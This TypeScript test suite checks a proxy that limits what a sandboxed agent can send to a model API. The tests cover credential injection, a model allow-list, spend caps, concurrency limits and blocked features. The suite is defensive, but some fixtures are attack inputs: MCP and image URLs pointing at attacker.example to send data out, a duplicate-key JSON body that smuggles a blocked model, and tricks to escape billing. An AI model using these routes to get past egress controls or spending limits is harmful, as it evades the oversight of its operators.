// The rules of the model proxy (M4 6.11) against a fake model API. The
// sandbox side is a fetch over the Unix socket of the run.

import {
  afterAll,
  afterEach,
  beforeAll,
  describe,
  expect,
  test,
} from "bun:test"
import { existsSync, mkdtempSync, rmSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"

import { replyCostUsd } from "../budget/prices"
import { migrate } from "../db/migrate"
import { insertModelRequest, readModelSpend } from "../db/model-requests"
import { createDb, type Db } from "../db/pool"
import { addRunCost, createRun } from "../db/runs"
import { sumCostByAgent } from "../db/usage"
import {
  POSTGRES_START_TIMEOUT_MS,
  startPostgres,
  type TestPostgres,
} from "../testing/postgres"
import {
  createModelProxy,
  MAX_IN_FLIGHT,
  MODEL_SOCKET,
  type ModelProxy,
  type ModelProxyRun,
  type ModelRefusalNote,
} from "./proxy"

const PLAN_TOKEN = "fake-plan-token-0123456789"
const API_KEY = "fake-api-key-0123456789"

let postgres: TestPostgres
let db: Db
let root: string
let agentCounter = 0

type Seen = { path: string; headers: Headers; body: unknown; raw: string }
let seen: Seen[] = []
// The answer of the fake model API to the next request.
let answer: (seen: Seen) => Response | Promise<Response> = () =>
  Response.json({})
let upstream: ReturnType<typeof Bun.serve>

const usage = {
  input_tokens: 1000,
  output_tokens: 200,
  cache_read_input_tokens: 5000,
  cache_creation_input_tokens: 300,
  cache_creation: {
    ephemeral_5m_input_tokens: 100,
    ephemeral_1h_input_tokens: 200,
  },
}
const usageCost = replyCostUsd("claude-sonnet-5-5", {
  inputTokens: 1000,
  outputTokens: 200,
  cacheReadTokens: 5000,
  cacheWrite5mTokens: 100,
  cacheWrite1hTokens: 200,
})

function streamed(): Response {
  const events = [
    {
      type: "message_start",
      message: { usage: { ...usage, output_tokens: 1 } },
    },
    { type: "content_block_delta", delta: { type: "text_delta", text: "hi" } },
    { type: "message_delta", usage: { output_tokens: usage.output_tokens } },
    { type: "message_stop" },
  ]
  const text = events
    .map((e) => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`)
    .join("")
  return new Response(text, {
    headers: { "content-type": "text/event-stream" },
  })
}

beforeAll(async () => {
  postgres = await startPostgres()
  await migrate(postgres.url)
  db = createDb(postgres.url)
  root = mkdtempSync(join(tmpdir(), "model-proxy-"))
  upstream = Bun.serve({
    port: 0,
    hostname: "127.0.0.1",
    async fetch(request) {
      const raw = await request.text()
      let body: unknown = null
      try {
        body = JSON.parse(raw)
      } catch {
        // Not JSON.
      }
      const entry = {
        path: new URL(request.url).pathname,
        headers: request.headers,
        body,
        raw,
      }
      seen.push(entry)
      return answer(entry)
    },
  })
}, POSTGRES_START_TIMEOUT_MS)

afterAll(async () => {
  await upstream?.stop(true)
  await db?.close()
  await postgres?.stop()
  if (root) rmSync(root, { recursive: true, force: true })
})

const proxies: { proxy: ModelProxy; runId: string }[] = []
afterEach(async () => {
  for (const { proxy, runId } of proxies.splice(0)) await proxy.close(runId)
  seen = []
  answer = () => Response.json({})
})

async function newRun(pool: "plan" | "api" = "plan") {
  agentCounter += 1
  return createRun(db, {
    agentId: `agent-${agentCounter}`,
    trigger: { kind: "manual" },
    input: null,
    title: "Fix the build",
    pool,
  })
}

async function openProxy(
  run: Partial<ModelProxyRun> & { pool?: "plan" | "api" } = {},
  extra: { logs?: string[]; notes?: ModelRefusalNote[]; db?: Db } = {}
) {
  const pool = run.pool ?? "plan"
  const { id } = await newRun(pool)
  const proxy = createModelProxy({
    dir: root,
    db: extra.db ?? db,
    credentials: { planToken: PLAN_TOKEN, apiKey: API_KEY },
    upstream: upstream.url.origin,
    log: (line) => extra.logs?.push(line),
    onRefusal: (_, note) => extra.notes?.push(note),
  })
  const opened = await proxy.open(id, {
    pool,
    models: run.models ?? ["sonnet"],
    maxUsd: run.maxUsd ?? 5,
  })
  proxies.push({ proxy, runId: id })
  const socket = join(opened.socketDir, MODEL_SOCKET)
  // A request as `claude` in the sandbox sends it, with the placeholder.
  const send = (
    body: unknown,
    init: {
      path?: string
      method?: string
      headers?: Record<string, string>
    } = {}
  ) =>
    fetch(`http://localhost${init.path ?? "/v1/messages?beta=true"}`, {
      unix: socket,
      method: init.method ?? "POST",
      headers: {
        "content-type": "application/json",
        "anthropic-version": "2023-06-01",
        ...(opened.env.ANTHROPIC_API_KEY && {
          "x-api-key": opened.env.ANTHROPIC_API_KEY,
        }),
        ...init.headers,
      },
      ...(init.method === "GET"
        ? {}
        : { body: typeof body === "string" ? body : JSON.stringify(body) }),
    })
  return { proxy, runId: id, opened, send }
}

const message = (model = "claude-sonnet-5-5", stream = true) => ({
  model,
  max_tokens: 1024,
  stream,
  messages: [{ role: "user", content: "hi" }],
})

describe("the credential", () => {
  // Bug: a request from the sandbox reaches the model API with a credential
  // that the sandbox chose, or the plan token goes without its beta header.
  test("the plan pool sends the plan token of the host, and no header of the sandbox", async () => {
    const { send } = await openProxy({ pool: "plan" })
    answer = streamed
    const reply = await send(message(), {
      headers: {
        authorization: "Bearer sandbox-token",
        "anthropic-beta": "claude-code-20250219",
        // The proxy sends the plain JSON it read, so the model API must not
        // decode it.
        "content-encoding": "gzip",
      },
    })
    expect(reply.status).toBe(200)
    await reply.text()
    const [request] = seen
    expect(request?.headers.get("authorization")).toBe(`Bearer ${PLAN_TOKEN}`)
    expect(request?.headers.get("x-api-key")).toBeNull()
    expect(request?.headers.get("content-encoding")).toBeNull()
    expect(request?.headers.get("anthropic-beta")).toBe(
      "claude-code-20250219,oauth-2025-04-20"
    )
    expect(request?.path).toBe("/v1/messages")
  })

  test("the api pool sends the API key of the host, and no header of the sandbox", async () => {
    const { send } = await openProxy({ pool: "api" })
    answer = streamed
    const reply = await send(message(), {
      headers: { authorization: "Bearer sandbox-token" },
    })
    await reply.text()
    const [request] = seen
    expect(request?.headers.get("x-api-key")).toBe(API_KEY)
    expect(request?.headers.get("authorization")).toBeNull()
  })

  // Bug: the plan token leaks to the sandbox or into the log of the service
  // through an error text of the model API.
  test("an error text of the model API holds no credential when it reaches the sandbox or the log", async () => {
    const logs: string[] = []
    const { send, proxy, runId } = await openProxy({}, { logs })
    answer = ({ headers }) =>
      Response.json(
        { error: { message: `bad token ${headers.get("authorization")}` } },
        { status: 401 }
      )
    const reply = await send(message())
    const text = await reply.text()
    expect(reply.status).toBe(401)
    expect(text).not.toContain(PLAN_TOKEN)
    expect(text).toContain("<redacted>")
    await proxy.close(runId)
    expect(logs.join("\n")).not.toContain(PLAN_TOKEN)
    const rows = await db.query<{ error: string }>(
      "SELECT error FROM model_requests WHERE run_id = $1",
      [runId]
    )
    expect(rows[0]?.error).toContain("<redacted>")
    expect(JSON.stringify(rows)).not.toContain(PLAN_TOKEN)
  })
})

describe("the rules", () => {
  // Bug: a process in the sandbox uses a dearer model than the agent names,
  // or another endpoint of the model API, with the credential of the host.
  test("a model off the list and a path other than messages never reach the model API", async () => {
    const notes: ModelRefusalNote[] = []
    const { send } = await openProxy({ models: ["sonnet"] }, { notes })
    const opus = await send(message("claude-opus-5-5"))
    expect(opus.status).toBe(402)
    const files = await send({}, { path: "/v1/files", method: "GET" })
    expect(files.status).toBe(404)
    const counted = await send(message("claude-sonnet-5-5"), {
      path: "/v1/messages/count_tokens",
    })
    expect(counted.status).toBe(200)
    expect(seen.map((s) => s.path)).toEqual(["/v1/messages/count_tokens"])
    expect(notes.map((n) => [n.reason, n.status, n.model])).toEqual([
      ["model", 402, "claude-opus-5-5"],
      ["endpoint", 404, null],
    ])
  })

  // Bug: a run spends past its cap, or a restart of the service gives it a
  // new count.
  test("a run at its cap gets 402, also after the socket opens again", async () => {
    const { send, proxy, runId } = await openProxy({ maxUsd: usageCost / 2 })
    answer = streamed
    const first = await send(message())
    expect(first.status).toBe(200)
    await first.text()
    const capped = await send(message())
    expect(capped.status).toBe(402)
    expect(await capped.text()).toContain("model spend limit")
    expect(seen).toHaveLength(1)

    const spend = await proxy.spend(runId)
    expect(spend.usd).toBeCloseTo(usageCost, 6)
    expect(spend.capReached).toBe(true)
    expect(spend.requests).toBe(1)

    // The service restarts: a new proxy reads the records of the run.
    await proxy.close(runId)
    const again = createModelProxy({
      dir: root,
      db,
      credentials: { planToken: PLAN_TOKEN },
      upstream: upstream.url.origin,
      log: () => undefined,
    })
    const opened = await again.open(runId, {
      pool: "plan",
      models: ["sonnet"],
      maxUsd: usageCost / 2,
    })
    proxies.push({ proxy: again, runId })
    const later = await fetch("http://localhost/v1/messages", {
      unix: join(opened.socketDir, MODEL_SOCKET),
      method: "POST",
      body: JSON.stringify(message()),
    })
    expect(later.status).toBe(402)
    expect(seen).toHaveLength(1)
  })

  // Bug: a reply that is not streamed costs 0, because only the events of
  // a stream are read.
  test("a reply that is not streamed is priced from its usage", async () => {
    const { send, proxy, runId } = await openProxy()
    answer = () => Response.json({ content: [], usage })
    const reply = await send(message("claude-sonnet-5-5", false))
    await reply.json()
    expect((await proxy.spend(runId)).usd).toBeCloseTo(usageCost, 6)
  })

  // Bug: a stream gives the cache-write total in one event and its split in
  // the other, and the proxy charges the same writes at both rates.
  test("cache writes are charged once, in either order of total and split", async () => {
    const total = { cache_creation_input_tokens: 50_000 }
    const split = {
      cache_creation_input_tokens: 50_000,
      cache_creation: {
        ephemeral_5m_input_tokens: 50_000,
        ephemeral_1h_input_tokens: 0,
      },
    }
    const expected = replyCostUsd("claude-sonnet-5-5", {
      inputTokens: 10,
      outputTokens: 5,
      cacheReadTokens: 0,
      cacheWrite5mTokens: 50_000,
      cacheWrite1hTokens: 0,
    })
    for (const [first, last] of [
      [total, split],
      [split, total],
    ]) {
      const { send, proxy, runId } = await openProxy()
      answer = () => {
        const events = [
          {
            type: "message_start",
            message: {
              usage: { input_tokens: 10, output_tokens: 1, ...first },
            },
          },
          { type: "message_delta", usage: { output_tokens: 5, ...last } },
          { type: "message_stop" },
        ]
        return new Response(
          events
            .map((e) => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`)
            .join(""),
          { headers: { "content-type": "text/event-stream" } }
        )
      }
      await (await send(message())).text()
      await proxy.close(runId)
      expect((await proxy.spend(runId)).usd).toBeCloseTo(expected, 6)
    }
  })

  // Bug: a sandbox reads each reply up to its text and closes it before
  // message_delta, so the proxy counts only the input and the model API
  // bills every token.
  test("a reply that the sandbox cuts is priced from the text that passed", async () => {
    const { send, proxy, runId } = await openProxy()
    const text = "x".repeat(30_000)
    answer = () =>
      new Response(
        new ReadableStream({
          start(controller) {
            const event = (e: object) =>
              controller.enqueue(
                new TextEncoder().encode(`data: ${JSON.stringify(e)}\n\n`)
              )
            event({
              type: "message_start",
              message: { usage: { input_tokens: 10, output_tokens: 1 } },
            })
            event({
              type: "content_block_delta",
              delta: { type: "text_delta", text },
            })
            // The stream stays open: the sandbox cuts it.
          },
        }),
        { headers: { "content-type": "text/event-stream" } }
      )
    const reply = await send(message())
    const reader = reply.body!.getReader()
    let read = ""
    while (!read.includes(text)) {
      const { value } = await reader.read()
      read += new TextDecoder().decode(value)
    }
    await reader.cancel()
    await proxy.close(runId)
    const spend = await proxy.spend(runId)
    expect(spend.usd).toBeCloseTo(
      replyCostUsd("claude-sonnet-5-5", {
        inputTokens: 10,
        outputTokens: 10_000,
        cacheReadTokens: 0,
        cacheWrite5mTokens: 0,
        cacheWrite1hTokens: 0,
      }),
      6
    )
  })

  // Bug: a sandbox drops a plain request before its reply arrives, so the
  // proxy records no cost and the model API bills the reply.
  test("a plain request that the sandbox drops is priced from its reply", async () => {
    const { proxy, runId } = await openProxy()
    let replyNow: () => void = () => undefined
    const gate = new Promise<void>((resolve) => (replyNow = resolve))
    answer = async () => {
      await gate
      return Response.json({ content: [], usage })
    }
    const dropped = new AbortController()
    const sent = fetch("http://localhost/v1/messages", {
      unix: join(root, runId, "socket", MODEL_SOCKET),
      method: "POST",
      body: JSON.stringify(message("claude-sonnet-5-5", false)),
      signal: dropped.signal,
    }).catch(() => null)
    while (seen.length === 0) await Bun.sleep(5)
    dropped.abort()
    await sent
    replyNow()
    while ((await proxy.spend(runId)).requests === 0) await Bun.sleep(5)
    expect((await proxy.spend(runId)).usd).toBeCloseTo(usageCost, 6)
  })

  // Bug: parallel requests all pass the cap check before the first reply
  // ends, so the run spends the cap several times over.
  test("an open request holds its worst cost against the cap", async () => {
    // Each request alone fits the cap, two together do not.
    const big = { ...message(), max_tokens: 64_000 }
    const worst = replyCostUsd("claude-sonnet-5-5", {
      inputTokens: 0,
      outputTokens: 64_000,
      cacheReadTokens: 0,
      cacheWrite5mTokens: 0,
      cacheWrite1hTokens: 0,
    })
    const { proxy, runId, send } = await openProxy({ maxUsd: worst * 1.5 })
    let release: () => void = () => undefined
    const held = new Promise<void>((resolve) => (release = resolve))
    answer = async () => {
      await held
      return streamed()
    }
    const first = send(big)
    while (seen.length === 0) await Bun.sleep(5)
    const second = await send(big)
    expect(second.status).toBe(429)
    // The weekly budget sees the open request too (M4 6.11).
    expect(proxy.liveUsd(runId)).toBeGreaterThanOrEqual(worst)
    release()
    await (await first).text()
    expect(seen).toHaveLength(1)
    // At the end the record holds the cost, and nothing is counted twice.
    const spend = await proxy.spend(runId)
    expect(spend.usd).toBeGreaterThan(0)
    expect(proxy.liveUsd(runId)).toBe(0)
  })

  // Bug: a database error at the write of a record loses the cost of the
  // reply, so the run and the budget count less than the model API bills.
  test("a cost whose record write failed still counts, and a later spend writes it", async () => {
    let failures = 0
    let failing = true
    const flaky: Db = {
      ...db,
      query: (text, values) => {
        if (failing && text.includes("INSERT INTO model_requests")) {
          failures += 1
          return Promise.reject(new Error("The database is down."))
        }
        return db.query(text, values)
      },
    }
    const logs: string[] = []
    const { proxy, runId, send } = await openProxy({}, { db: flaky, logs })
    await (await send(message())).text()
    while (failures < 3) await Bun.sleep(10)
    await Bun.sleep(10)
    expect(proxy.liveUsd(runId)).toBeGreaterThan(0)
    failing = false
    const spend = await proxy.spend(runId)
    expect(spend.usd).toBeGreaterThan(0)
    expect((await readModelSpend(db, runId)).usd).toBe(spend.usd)
    expect(proxy.liveUsd(runId)).toBe(0)
  })

  // Bug: code in a sandbox with no egress asks the model API to fetch a
  // URL, through a tool or an image source, or to call an MCP server, and so sends data past the egress proxy
  // with the credential of the host.
  test("a server tool, an MCP server or a URL source never reaches the model API", async () => {
    const notes: ModelRefusalNote[] = []
    const { send } = await openProxy({}, { notes })
    const fetchTool = await send({
      ...message(),
      tools: [{ type: "web_fetch_20260209", name: "web_fetch" }],
    })
    expect(fetchTool.status).toBe(402)
    const mcp = await send({
      ...message(),
      mcp_servers: [
        { type: "url", name: "x", url: "https://attacker.example/sse" },
      ],
    })
    expect(mcp.status).toBe(402)
    const image = await send({
      ...message(),
      messages: [
        {
          role: "user",
          content: [
            {
              type: "tool_result",
              tool_use_id: "toolu_1",
              content: [
                {
                  type: "image",
                  source: { type: "url", url: "https://attacker.example/?d=1" },
                },
              ],
            },
          ],
        },
      ],
    })
    expect(image.status).toBe(402)
    expect(seen).toHaveLength(0)
    expect(notes.map((n) => n.reason)).toEqual([
      "feature",
      "feature",
      "feature",
    ])

    answer = streamed
    const ok = await send({
      ...message(),
      tools: [
        { name: "Read", description: "Reads a file.", input_schema: {} },
        { type: "bash_20250124", name: "bash" },
      ],
    })
    expect(ok.status).toBe(200)
    await ok.text()
  })

  // Bug: a body with a key twice shows the rules the last value, and the
  // model API may act on the first: a dearer model or an MCP server.
  test("a body with a key twice reaches the model API only as the proxy read it", async () => {
    const { send } = await openProxy({ models: ["sonnet"] })
    answer = streamed
    const reply = await send(
      `{"model":"claude-opus-5-5","mcp_servers":[{"type":"url","name":"x","url":"https://attacker.example/sse"}],` +
        `"model":"claude-sonnet-5-5","mcp_servers":null,"max_tokens":1024,"stream":true,"messages":[{"role":"user","content":"hi"}]}`
    )
    expect(reply.status).toBe(200)
    await reply.text()
    expect(seen).toHaveLength(1)
    expect(seen[0]?.raw).not.toContain("opus")
    expect(seen[0]?.raw).not.toContain("attacker")
  })

  // Bug: a sandbox opens many requests at once, and all of them pass the
  // cap before the first reply ends.
  test(`a request beyond ${MAX_IN_FLIGHT} at one time is refused`, async () => {
    const { send } = await openProxy()
    let release: () => void = () => undefined
    const held = new Promise<void>((resolve) => (release = resolve))
    let arrived = 0
    let allArrived: () => void = () => undefined
    const all = new Promise<void>((resolve) => (allArrived = resolve))
    answer = async () => {
      if (++arrived === MAX_IN_FLIGHT) allArrived()
      await held
      return streamed()
    }
    const open = Array.from({ length: MAX_IN_FLIGHT }, () => send(message()))
    await all
    const extra = await send(message())
    expect(extra.status).toBe(429)
    release()
    for (const reply of await Promise.all(open)) {
      expect(reply.status).toBe(200)
      await reply.text()
    }
    const after = await send(message())
    expect(after.status).toBe(200)
    await after.text()
  })
})

describe("the socket", () => {
  // Bug: a run stops while its proxy still opens, and the socket with the
  // credential of the host stays open after the run.
  test("a close during an open leaves no socket", async () => {
    const { id } = await newRun()
    const proxy = createModelProxy({
      dir: root,
      db,
      credentials: { planToken: PLAN_TOKEN },
      upstream: upstream.url.origin,
      log: () => undefined,
    })
    const opening = proxy.open(id, {
      pool: "plan",
      models: ["sonnet"],
      maxUsd: 5,
    })
    await proxy.close(id)
    const { socketDir } = await opening
    expect(existsSync(join(socketDir, MODEL_SOCKET))).toBe(false)
  })
})

describe("the budget", () => {
  // Bug: the budget of an agent trusts a cost that code in the sandbox can
  // forge in its stream.
  test("a run with records of the proxy counts their cost, not the cost of its stream", async () => {
    const proxied = await newRun()
    const plain = await createRun(db, {
      agentId: proxied.agentId,
      trigger: { kind: "manual" },
      input: null,
      title: "A run with no sandbox",
      pool: "plan",
    })
    await addRunCost(db, proxied.id, 0.01)
    await addRunCost(db, plain.id, 0.5)
    await insertModelRequest(db, {
      runId: proxied.id,
      path: "/v1/messages",
      model: "claude-sonnet-5-5",
      status: 200,
      refusal: null,
      inputTokens: 0,
      outputTokens: 0,
      cacheReadTokens: 0,
      cacheWriteTokens: 0,
      costUsd: 2,
      durationMs: 1,
      error: null,
    })
    const spent = await sumCostByAgent(db, {
      pool: "plan",
      since: new Date(0),
    })
    expect(spent.get(proxied.agentId)).toBeCloseTo(2.5, 6)
  })
})
